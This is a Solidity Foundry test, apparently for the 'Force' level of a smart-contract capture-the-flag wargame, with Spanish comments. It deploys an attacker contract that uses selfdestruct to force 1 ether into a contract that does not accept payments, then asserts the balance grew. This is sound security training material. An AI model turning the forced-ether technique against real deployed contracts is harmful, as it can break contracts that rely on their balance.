// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/Force.sol";
import "../src/exploits/ForceAttacker.sol";

contract ForceTest is Test {
    Force level;
    address attacker = makeAddr("attacker");

    function setUp() public {
        level = new Force();
        vm.deal(attacker, 1 ether);
    }

    function test_Exploit() public {
        assertEq(address(level).balance, 0);

        // selfdestruct envía el ETH al Force por la fuerza
        vm.prank(attacker);
        new ForceAttacker{value: 1 ether}(payable(address(level)));

        assertGt(address(level).balance, 0, "no se forzo saldo");
    }
}
